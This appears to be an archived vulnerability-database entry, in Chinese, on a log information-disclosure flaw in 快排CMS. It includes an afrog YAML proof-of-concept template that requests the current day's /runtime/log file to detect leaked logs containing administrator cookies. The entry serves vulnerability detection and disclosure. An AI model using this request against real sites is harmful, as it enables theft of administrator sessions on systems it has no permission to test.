---
title: 'kpcms-socket-login-info-disclosure: 快排CMS Socket.php 日志信息泄露漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: kpcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kpcms-socket-login-info-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/7FNzUL-ryxJIL4ZK5HtVGkrDw-aniUPOZkGkmo_wtqEwMJ1DRx8kh3JChw8oHVCHWqperDK0kaA53F4qbpn8HglbZNqyYQ9fUInaidvbEHiz9JLqvQ7NvYuUU4r8_fcUjmY1r9tJeALg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E5%BF%AB%E6%8E%92CMS-Socket.php-%E6%97%A5%E5%BF%97%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3756927.html
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/%E5%BF%AB%E6%8E%92CMS/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/_book/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E5%BF%AB%E6%8E%92CMS/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://cn-sec.com/archives/759355.html
- https://github.com/Threekiii/Awesome-POC
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-24697
---

# kpcms-socket-login-info-disclosure: 快排CMS Socket.php 日志信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7FNzUL-ryxJIL4ZK5HtVGkrDw-aniUPOZkGkmo_wtqEwMJ1DRx8kh3JChw8oHVCHWqperDK0kaA53F4qbpn8HglbZNqyYQ9fUInaidvbEHiz9JLqvQ7NvYuUU4r8_fcUjmY1r9tJeALg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：kpcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

快排CMS 默认开启日志记录，由于日志名为时间作为文件名，造成管理员的Cookie泄露

## PoC

```yaml
id: kpcms-socket-login-info-disclosure

info:
  name: 快排CMS Socket.php 日志信息泄露漏洞
  author: daffainfo
  severity: medium
  verified: false
  description: |-
    快排CMS 默认开启日志记录，由于日志名为时间作为文件名，造成管理员的Cookie泄露
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/%E5%BF%AB%E6%8E%92CMS%20Socket.php%20%E6%97%A5%E5%BF%97%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
  tags: kpcms,log,fileread
  created: 2023/09/03

set:
  foldername: year(0) + month(0)
  filename: day(0)
rules:
  r0:
    request:
      method: GET
      path: /runtime/log/{{foldername}}/{{filename}}.log
    expression: response.status == 200 && response.body.bcontains(b'运行时间') && response.body.bcontains(b'吞吐率') && response.body.bcontains(b'内存消耗')
expression: r0()
```

独立文件：[`pocs/2025/2025_kpcms-socket-login-info-disclosure-快排cms-socket-php-日志信息泄露漏洞.yaml`](../../pocs/2025/2025_kpcms-socket-login-info-disclosure-快排cms-socket-php-日志信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kpcms-socket-login-info-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/%E5%BF%AB%E6%8E%92CMS-Socket.php-%E6%97%A5%E5%BF%97%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3756927.html
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/%E5%BF%AB%E6%8E%92CMS/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=zE0KEPGJ
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/_book/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/%E5%BF%AB%E6%8E%92CMS/%E5%BF%AB%E6%8E%92CMS%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://cn-sec.com/archives/759355.html
- https://github.com/Threekiii/Awesome-POC
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-24697
